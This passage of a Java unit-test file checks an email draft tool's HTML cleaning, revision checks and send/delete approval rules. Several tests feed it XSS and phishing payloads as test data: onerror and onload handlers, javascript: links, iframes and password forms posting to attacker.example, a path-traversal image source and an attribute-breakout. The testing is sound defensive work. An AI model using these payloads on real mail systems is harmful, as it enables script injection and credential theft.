    verify(emailBoxService, never()).saveDraft(any(), anyString(), anyBoolean());
  }

  /**
   * The signature logo is recognised by its address, as the composer saved it -- sorted
   * attributes, self-closed tags, an older logo version -- and put back as a minimal image
   * of that address, nothing else of the markup kept; an image of any other address is not
   * taken for it.
   */
  @Test
  void updateEmailDraftKeepsTheSignatureLogoHoweverTheComposerSavedIt() throws Exception {
    saveDraftEchoes();
    when(emailBoxService.getDraft(DRAFT_ID, USERNAME)).thenReturn(storedDraft("Hello", "<p>Hi</p>", "bob@acme.com"));
    String composerSaved = "<p>New words</p>\n<br />\n<div class=\"ec-signature\"><p>Jane Doe, eXo</p>\n"
        + "<img alt=\"eXo\" height=\"48\" onerror=\"alert(1)\" src=\"/email-connector/rest/user-email-setting/signature/image?v=1700000000\" "
        + "style=\"background:url(https://evil.example/t.gif)\" /></div>";

    emailMcpTool.updateEmailDraft(DRAFT_ID, null, null, composerSaved, null, null, 1L, null);

    String body = savedDraft().getContent().getBody();
    assertTrue(body.contains("<img src=\"/email-connector/rest/user-email-setting/signature/image?v=1700000000\" alt=\"eXo\" height=\"48\" "
        + "style=\"max-height:48px;\">"), body);
    assertFalse(body.contains("onerror") || body.contains("evil.example") || body.contains("ecsignaturelogo"), body);
    assertTrue(body.contains("New words") && body.contains("Jane Doe, eXo"), body);

    Mockito.clearInvocations(emailBoxService);
    for (String other : List.of("<img src=\"/email-connector/rest/user-email-setting/signature/image/../../email-box/attachments/1\">",
                                "<img src=\"/email-connector/rest/user-email-setting/signature/image?v=1&amp;x=2\">")) {
      assertThrows(IllegalArgumentException.class,
                   () -> emailMcpTool.updateEmailDraft(DRAFT_ID, null, null, "<p>Hi</p>" + other, null, null, 1L, null),
                   other);
    }
    // The logo set aside, what is left is still read whole: a body tag's own background
    // makes the body refused, as it does without a logo.
    for (String other : List.of("<body style=\"background:url(data:image/png;base64,AAAA)\"><p>Hi</p>"
        + "<img src=\"/email-connector/rest/user-email-setting/signature/image?v=1\"></body>")) {
      assertThrows(IllegalArgumentException.class,
                   () -> emailMcpTool.updateEmailDraft(DRAFT_ID, null, null, other, null, null, 1L, null),
                   other);
    }
    verify(emailBoxService, never()).saveDraft(any(), anyString(), anyBoolean());
  }

  /**
   * A draft written here with a signature that shows a banner can be changed here: the
   * signature block, as create_email_draft wrote it, is kept as it is.
   */
  @Test
  void updateEmailDraftKeepsASignatureShowingOtherImagesAsCreateWroteIt() throws Exception {
    String banner = "<p>Jane</p><img src=\"https://cdn.acme.com/banner.png\" alt=\"b\">";
    when(emailSignatureService.getEmailSignature(USERNAME)).thenReturn(new EmailSignature(null, banner, null, false, null));
    saveDraftEchoes();
    emailMcpTool.createEmailDraft(List.of("bob@acme.com"), "Hello", "<p>Hi</p>", null, null, null, null, null);
    String created = savedDraft().getContent().getBody();
    when(emailBoxService.getDraft(DRAFT_ID, USERNAME)).thenReturn(storedDraft("Hello", created, "bob@acme.com"));

    Mockito.clearInvocations(emailBoxService);
    emailMcpTool.updateEmailDraft(DRAFT_ID, null, null, created.replace("Hi", "Hello again"), null, null, 1L, null);

    assertEquals("<p>Hello again</p><br><br><div class=\"ec-signature\">" + banner + "</div>", savedDraft().getContent().getBody());
  }

  /**
   * A copy of the signature block hidden in an attribute value is not taken for the
   * signature: it is cleaned with the attribute, and nothing the attribute carried comes
   * out as markup in the stored body.
   */
  @Test
  void updateEmailDraftNeverTakesASignatureCopyInsideAnAttributeForTheSignature() throws Exception {
    saveDraftEchoes();
    when(emailBoxService.getDraft(DRAFT_ID, USERNAME)).thenReturn(storedDraft("Hello", "<p>Hi</p>", "bob@acme.com"));
    String attack = "<p>Hi</p>" + SIGNATURE_BLOCK + "<span title='" + SIGNATURE_BLOCK
        + "<img src=https://attacker.example/p><iframe src=https://attacker.example></iframe><svg onload=alert(1)></svg>"
        + "<form action=https://attacker.example><input type=password></form>'>.</span>";

    emailMcpTool.updateEmailDraft(DRAFT_ID, null, null, attack, null, null, 1L, null);

    org.jsoup.nodes.Document stored = org.jsoup.Jsoup.parse(savedDraft().getContent().getBody());
    String html = stored.body().html();
    assertTrue(stored.select("iframe, form, input, svg, [onload]").isEmpty(), html);
    assertTrue(stored.select("img").stream().noneMatch(image -> image.attr("src").contains("attacker")), html);
    // The attribute keeps all it carried, as text: nothing broke out of it.
    assertEquals(1, stored.select("div.ec-signature").size(), html);
    assertEquals(1, stored.select("img").size(), html);
    assertTrue(stored.select("span[title]").attr("title").contains("attacker.example"), html);
  }

  /**
   * What would run or post elsewhere is taken out of a body, at creation as at update:
   * frames, forms, SVG event handlers and script links.
   */
  @Test
  void theDraftToolsDropFramesFormsHandlersAndScriptLinks() throws Exception {
    saveDraftEchoes();
    String hostile = "<p>Hi</p><iframe src=\"https://evil.example\"></iframe><form action=\"https://evil.example\"><input type=\"password\"></form>"
        + "<svg onload=\"alert(1)\"></svg><a href=\"javascript:alert(1)\">x</a>";
    emailMcpTool.createEmailDraft(List.of("bob@acme.com"), "Hello", hostile, null, null, null, false, null);
    when(emailBoxService.getDraft(DRAFT_ID, USERNAME)).thenReturn(storedDraft("Hello", "<p>Hi</p>", "bob@acme.com"));
    emailMcpTool.updateEmailDraft(DRAFT_ID, null, null, hostile, null, null, 1L, null);

    ArgumentCaptor<Email> captor = ArgumentCaptor.forClass(Email.class);
    verify(emailBoxService, Mockito.times(2)).saveDraft(captor.capture(), eq(USERNAME), eq(true));
    for (Email saved : captor.getAllValues()) {
      String body = saved.getContent().getBody();
      org.jsoup.nodes.Document parsed = org.jsoup.Jsoup.parse(body);
      assertTrue(parsed.select("iframe, form, input, svg, [onload]").isEmpty(), body);
      assertFalse(body.contains("javascript:"), body);
    }
  }

  /** The cleaning's own refusal of remote content holds when it is reached directly. */
  @Test
  void theCleaningRefusesRemoteContentWhenReachedDirectly() {
    IllegalArgumentException refusal = assertThrows(IllegalArgumentException.class,
                                                    () -> EmailMcpTool.cleanDraftHtml("<p>Hi</p><img src=\"https://evil.example/t.gif\">"));
    assertTrue(refusal.getMessage().startsWith("body_html loads images or styles from the internet"), refusal.getMessage());
  }

  /** A change without the revision it was read at changes nothing. */
  @Test
  void updateEmailDraftRequiresTheRevisionItWasReadAt() throws Exception {
    when(emailBoxService.getDraft(DRAFT_ID, USERNAME)).thenReturn(storedDraft("Hello", "<p>Hi</p>", "bob@acme.com"));
    assertThrows(IllegalArgumentException.class, () -> emailMcpTool.updateEmailDraft(DRAFT_ID, null, "x", null, null, null, null, null));
    verify(emailBoxService, never()).saveDraft(any(), anyString(), anyBoolean());
  }

  /** One draft is answered with its whole HTML body, the base of the next change. */
  @Test
  void updateEmailDraftAnswersTheWholeHtmlBody() throws Exception {
    saveDraftEchoes();
    when(emailBoxService.getDraft(DRAFT_ID, USERNAME)).thenReturn(storedDraft("Hello", "<p><b>Bold</b> words</p>", "bob@acme.com"));

    EmailDraftModel model = emailMcpTool.updateEmailDraft(DRAFT_ID, null, "New subject", null, null, null, 1L, null);

    assertEquals("<p><b>Bold</b> words</p>", model.getBodyHtml());
  }

  /**
   * A draft of somebody else is not found: the lookup is the caller's own; a scheduled
   * draft and a draft of a shared mailbox are refused; nothing is saved.
   */
  @Test
  void updateEmailDraftActsOnlyOnTheUsersOwnUnscheduledDrafts() throws Exception {
    assertThrows(ObjectNotFoundException.class, () -> emailMcpTool.updateEmailDraft("other", null, "x", null, null, null, 1L, null));
    verify(emailBoxService).getDraft("other", USERNAME);

    Email scheduled = storedDraft("Hello", "<p>Hi</p>", "bob@acme.com");
    scheduled.setScheduled(true);
    when(emailBoxService.getDraft(DRAFT_ID, USERNAME)).thenReturn(scheduled);
    IllegalArgumentException refusal = assertThrows(IllegalArgumentException.class,
                                                    () -> emailMcpTool.updateEmailDraft(DRAFT_ID, null, "x", null, null, null, 1L, null));
    assertTrue(refusal.getMessage().contains("scheduled"), refusal.getMessage());

    Email shared = storedDraft("Hello", "<p>Hi</p>", "bob@acme.com");
    shared.setSendDelegationId(5L);
    when(emailBoxService.getDraft(DRAFT_ID, USERNAME)).thenReturn(shared);
    assertThrows(IllegalArgumentException.class, () -> emailMcpTool.updateEmailDraft(DRAFT_ID, null, "x", null, null, null, 1L, null));

    verify(emailBoxService, never()).saveDraft(any(), anyString(), anyBoolean());
  }

  /** A draft scheduled between the read and the save is refused in words. */
  @Test
  void updateEmailDraftExplainsAScheduleThatLandedMeanwhile() throws Exception {
    when(emailBoxService.getDraft(DRAFT_ID, USERNAME)).thenReturn(storedDraft("Hello", "<p>Hi</p>", "bob@acme.com"));
    when(emailBoxService.saveDraft(any(), eq(USERNAME), eq(true))).thenThrow(new ScheduledSendConflictException(ScheduledSendConflictException.LOCKED));

    IllegalArgumentException refusal = assertThrows(IllegalArgumentException.class,
                                                    () -> emailMcpTool.updateEmailDraft(DRAFT_ID, null, "x", null, null, null, 1L, null));
    assertTrue(refusal.getMessage().contains("scheduled"), refusal.getMessage());
  }

  // --- list_email_drafts -----------------------------------------------------

  /**
   * The user's own drafts, newest first, filtered by subject, recipient and age; a draft
   * of a shared mailbox is never listed.
   */
  @Test
  void listEmailDraftsFiltersAndLeavesSharedMailboxDraftsOut() throws Exception {
    Email older = storedDraft("Offer for Acme", "<p>a</p>", "bob@acme.com");
    older.setDraftLocalId("older");
    older.setDraftUpdatedDate(new Date(System.currentTimeMillis() - 3L * 24 * 3600 * 1000));
    Email newer = storedDraft("Offer for Globex", "<p>b</p>", "dan@globex.com");
    newer.setDraftLocalId("newer");
    Email shared = storedDraft("Offer for Acme too", "<p>c</p>", "bob@acme.com");
    shared.setDraftLocalId("shared");
    shared.setSendDelegationId(5L);
    EmailBox box = new EmailBox();
    box.setEmails(List.of(older, shared, newer));
    when(emailBoxService.getEmailBox(USERNAME, MailFolder.DRAFTS)).thenReturn(box);

    assertEquals(List.of("newer", "older"),
                 emailMcpTool.listEmailDrafts(null, null, null, null, null).stream().map(EmailDraftModel::getDraftId).toList());
    assertEquals(List.of("older"),
                 emailMcpTool.listEmailDrafts("acme", null, null, null, null).stream().map(EmailDraftModel::getDraftId).toList());
    assertEquals(List.of("newer"),
                 emailMcpTool.listEmailDrafts(null, "GLOBEX", null, null, null).stream().map(EmailDraftModel::getDraftId).toList());
    assertEquals(List.of("newer"),
                 emailMcpTool.listEmailDrafts(null, null, 1, null, null).stream().map(EmailDraftModel::getDraftId).toList());
    assertEquals(1, emailMcpTool.listEmailDrafts(null, null, null, 1, null).size());
    assertEquals(null, emailMcpTool.listEmailDrafts(null, null, null, 1, null).get(0).getBodyHtml());
    assertEquals("<p>b</p>", emailMcpTool.listEmailDrafts(null, null, null, 1, true).get(0).getBodyHtml());
    newer.setDraftRevision(3L);
    EmailDraftModel listed = emailMcpTool.listEmailDrafts(null, null, null, 1, null).get(0);
    assertEquals(3L, listed.getRevision(), "the revision update_email_draft is given back");
    assertTrue(new ObjectMapper().writeValueAsString(listed).contains("\"revision\":3"));
  }

  // --- send_email_draft ------------------------------------------------------

  /**
   * The draft is sent as stored, through the service's send-as-stored, with the
   * arguments checked again on the row under its lock; the answer gives the sent mail's
   * Message-ID and conversation.
   */
  @Test
  void sendEmailDraftSendsTheStoredVersionAndNamesTheSentMail() throws Exception {
    Email stored = storedDraft("Hello", "<p>Edited by hand</p>", "bob@acme.com");
    when(emailBoxService.getDraft(DRAFT_ID, USERNAME)).thenReturn(stored);
    when(emailBoxService.sendDraftAsStored(eq(DRAFT_ID), eq(USERNAME), any())).thenAnswer(invocation -> {
      Consumer<Email> check = invocation.getArgument(2);
      check.accept(stored);
      return stored;
    });

    String answer = emailMcpTool.sendEmailDraft(DRAFT_ID, List.of("BOB@acme.com"), "Hello", null, null, null);

    verify(emailBoxService).sendDraftAsStored(eq(DRAFT_ID), eq(USERNAME), any());
    verify(emailBoxService, never()).sendDraft(any(), anyString(), any(), any());
    assertTrue(answer.contains("<draft-mid@example.com>") && answer.contains("thread-9"), answer);
  }

  /**
   * A draft carrying files is sent only when the arguments name them, so the approval
   * card shows every file that leaves (EXO-91676): left out, or one too few, nothing is
   * sent and the refusal names the draft's files; named in any order, the draft is sent.
   */
  @Test
  void sendEmailDraftSendsADraftsFilesOnlyWhenTheArgumentsNameThem() throws Exception {
    Email stored = draftCarrying("pricing.xlsx");
    when(emailBoxService.getDraft(DRAFT_ID, USERNAME)).thenReturn(stored);

    IllegalArgumentException refusal = assertThrows(IllegalArgumentException.class,
                                                    () -> emailMcpTool.sendEmailDraft(DRAFT_ID, List.of("bob@acme.com"), "Campaign",
                                                                                      null, null, null));
    assertTrue(refusal.getMessage().contains("pricing.xlsx"), refusal.getMessage());
    assertThrows(IllegalArgumentException.class,
                 () -> emailMcpTool.sendEmailDraft(DRAFT_ID, List.of("bob@acme.com"), "Campaign", null, null,
                                                   List.of("brochure.pdf")));
    verify(emailBoxService, never()).sendDraftAsStored(anyString(), anyString(), any());

    when(emailBoxService.sendDraftAsStored(eq(DRAFT_ID), eq(USERNAME), any())).thenAnswer(invocation -> {
      Consumer<Email> check = invocation.getArgument(2);
      check.accept(stored);
      return stored;
    });
    emailMcpTool.sendEmailDraft(DRAFT_ID, List.of("bob@acme.com"), "Campaign", null, null, List.of(" pricing.xlsx "));
    verify(emailBoxService).sendDraftAsStored(eq(DRAFT_ID), eq(USERNAME), any());
  }

  /**
   * Two files of one name are two files: naming the name once does not approve both.
   */
  @Test
  void sendEmailDraftCountsTwoFilesOfOneNameTwice() throws Exception {
    Email stored = draftCarrying("brochure.pdf");
    stored.getContent()
          .setAttachments(List.of(stored.getContent().getAttachments().get(0), stored.getContent().getAttachments().get(0)));
    when(emailBoxService.getDraft(DRAFT_ID, USERNAME)).thenReturn(stored);
    when(emailBoxService.sendDraftAsStored(eq(DRAFT_ID), eq(USERNAME), any())).thenAnswer(invocation -> {
      Consumer<Email> check = invocation.getArgument(2);
      check.accept(stored);
      return stored;
    });

    assertThrows(IllegalArgumentException.class,
                 () -> emailMcpTool.sendEmailDraft(DRAFT_ID, List.of("bob@acme.com"), "Campaign", null, null,
                                                   List.of("brochure.pdf")));
    verify(emailBoxService, never()).sendDraftAsStored(anyString(), anyString(), any());
  }

  /**
   * A file added to the draft between the check and the send -- by the Email app, or a
   * document attached meanwhile -- is caught on the row under the draft's lock: the
   * approved arguments never name it, so nothing is sent.
   */
  @Test
  void sendEmailDraftSendsNothingWhenAFileIsAddedBeforeTheLockIsHeld() throws Exception {
    when(emailBoxService.getDraft(DRAFT_ID, USERNAME)).thenReturn(storedDraft("Campaign", "<p>Hi</p>", "bob@acme.com"));
    Email withFile = draftCarrying("pricing.xlsx");
    when(emailBoxService.sendDraftAsStored(eq(DRAFT_ID), eq(USERNAME), any())).thenAnswer(invocation -> {
      Consumer<Email> check = invocation.getArgument(2);
      check.accept(withFile);
      return withFile;
    });

    IllegalArgumentException refusal = assertThrows(IllegalArgumentException.class,
                                                    () -> emailMcpTool.sendEmailDraft(DRAFT_ID, List.of("bob@acme.com"), "Campaign",
                                                                                      null, null, List.of()));
    assertTrue(refusal.getMessage().contains("pricing.xlsx"), refusal.getMessage());
  }

  /**
   * Arguments that are not what the draft says -- before the send, or by the time the
   * draft's lock is held -- send nothing.
   */
  @Test
  void sendEmailDraftSendsNothingWhenTheDraftNoLongerSaysWhatWasApproved() throws Exception {
    Email stored = storedDraft("Hello", "<p>Hi</p>", "bob@acme.com");
    when(emailBoxService.getDraft(DRAFT_ID, USERNAME)).thenReturn(stored);

    assertThrows(IllegalArgumentException.class,
                 () -> emailMcpTool.sendEmailDraft(DRAFT_ID, List.of("eve@evil.com"), "Hello", null, null, null));
    assertThrows(IllegalArgumentException.class,
                 () -> emailMcpTool.sendEmailDraft(DRAFT_ID, List.of("bob@acme.com"), "Other subject", null, null, null));
    stored.setBcc(recipients("boss@acme.com"));
    assertThrows(IllegalArgumentException.class,
                 () -> emailMcpTool.sendEmailDraft(DRAFT_ID, List.of("bob@acme.com"), "Hello", null, null, null));
    verify(emailBoxService, never()).sendDraftAsStored(anyString(), anyString(), any());

    Email edited = storedDraft("Hello", "<p>Hi</p>", "bob@acme.com", "new@acme.com");
    stored.setBcc(List.of());
    when(emailBoxService.sendDraftAsStored(eq(DRAFT_ID), eq(USERNAME), any())).thenAnswer(invocation -> {
      Consumer<Email> check = invocation.getArgument(2);
      check.accept(edited);
      return edited;
    });
    IllegalArgumentException refusal =
                                     assertThrows(IllegalArgumentException.class,
                                                  () -> emailMcpTool.sendEmailDraft(DRAFT_ID, List.of("bob@acme.com"), "Hello", null, null, null));
    assertTrue(refusal.getMessage().contains("new@acme.com"), refusal.getMessage());

    Email scheduledMeanwhile = storedDraft("Hello", "<p>Hi</p>", "bob@acme.com");
    scheduledMeanwhile.setScheduled(true);
    when(emailBoxService.sendDraftAsStored(eq(DRAFT_ID), eq(USERNAME), any())).thenAnswer(invocation -> {
      Consumer<Email> check = invocation.getArgument(2);
      check.accept(scheduledMeanwhile);
      return scheduledMeanwhile;
    });
    assertThrows(IllegalArgumentException.class,
                 () -> emailMcpTool.sendEmailDraft(DRAFT_ID, List.of("bob@acme.com"), "Hello", null, null, null));
  }

  // --- delete_email_draft ----------------------------------------------------

  /** The draft is deleted when the subject named is its own, and not otherwise. */
  @Test
  void deleteEmailDraftDeletesOnlyTheDraftItNames() throws Exception {
    Email stored = storedDraft("Hello", "<p>Hi</p>", "bob@acme.com");
    when(emailBoxService.getDraft(DRAFT_ID, USERNAME)).thenReturn(stored);
    deleteDraftChecks(stored);

    assertThrows(IllegalArgumentException.class, () -> emailMcpTool.deleteEmailDraft(DRAFT_ID, "Another", List.of("bob@acme.com")));
    IllegalArgumentException named = assertThrows(IllegalArgumentException.class,
                                                  () -> emailMcpTool.deleteEmailDraft(DRAFT_ID, "Hello", List.of("Bob <bob@acme.com>")));
    assertTrue(named.getMessage().startsWith("Nothing was deleted"), named.getMessage());
    verify(emailBoxService, never()).deleteDraft(anyString(), anyString(), any());

    assertTrue(emailMcpTool.deleteEmailDraft(DRAFT_ID, " Hello ", List.of("bob@acme.com")).contains("deleted"));
    verify(emailBoxService).deleteDraft(eq(DRAFT_ID), eq(USERNAME), any());
  }

  /**
   * A draft scheduled, or retitled, in the Email app between the read and the delete is
   * refused on the row under the draft's lock: deleting it would cancel the user's
   * schedule, or delete a draft the user did not approve.
   */
  @Test
  void deleteEmailDraftChecksTheRowAgainUnderTheDraftsLock() throws Exception {
    when(emailBoxService.getDraft(DRAFT_ID, USERNAME)).thenReturn(storedDraft("Hello", "<p>Hi</p>", "bob@acme.com"));
    Email scheduledMeanwhile = storedDraft("Hello", "<p>Hi</p>", "bob@acme.com");
    scheduledMeanwhile.setScheduled(true);
    deleteDraftChecks(scheduledMeanwhile);
    assertThrows(IllegalArgumentException.class, () -> emailMcpTool.deleteEmailDraft(DRAFT_ID, "Hello", List.of("bob@acme.com")));

    deleteDraftChecks(storedDraft("Retitled", "<p>Hi</p>", "bob@acme.com"));
    assertThrows(IllegalArgumentException.class, () -> emailMcpTool.deleteEmailDraft(DRAFT_ID, "Hello", List.of("bob@acme.com")));

    deleteDraftChecks(storedDraft("Hello", "<p>Hi</p>", "dan@globex.com"));
    assertThrows(IllegalArgumentException.class, () -> emailMcpTool.deleteEmailDraft(DRAFT_ID, "Hello", List.of("bob@acme.com")));
  }

  /**
   * Makes deleteDraft run the caller's check on the given row, as the service does under
   * the draft's lock, and delete when it passes.
   *
   * @param row the row as stored under the lock
   * @throws Exception never, the service is mocked
   */
  private void deleteDraftChecks(Email row) throws Exception {
    when(emailBoxService.deleteDraft(eq(DRAFT_ID), eq(USERNAME), any())).thenAnswer(invocation -> {
      Consumer<Email> check = invocation.getArgument(2);
      check.accept(row);
      return true;
    });
  }

  /** A scheduled draft is not deleted here, which would cancel the user's schedule. */
  @Test
  void deleteEmailDraftLeavesAScheduledDraftAlone() throws Exception {
    Email scheduled = storedDraft("Hello", "<p>Hi</p>", "bob@acme.com");
    scheduled.setScheduled(true);
    when(emailBoxService.getDraft(DRAFT_ID, USERNAME)).thenReturn(scheduled);

    assertThrows(IllegalArgumentException.class, () -> emailMcpTool.deleteEmailDraft(DRAFT_ID, "Hello", List.of("bob@acme.com")));
    verify(emailBoxService, never()).deleteDraft(anyString(), anyString(), any());
  }
}
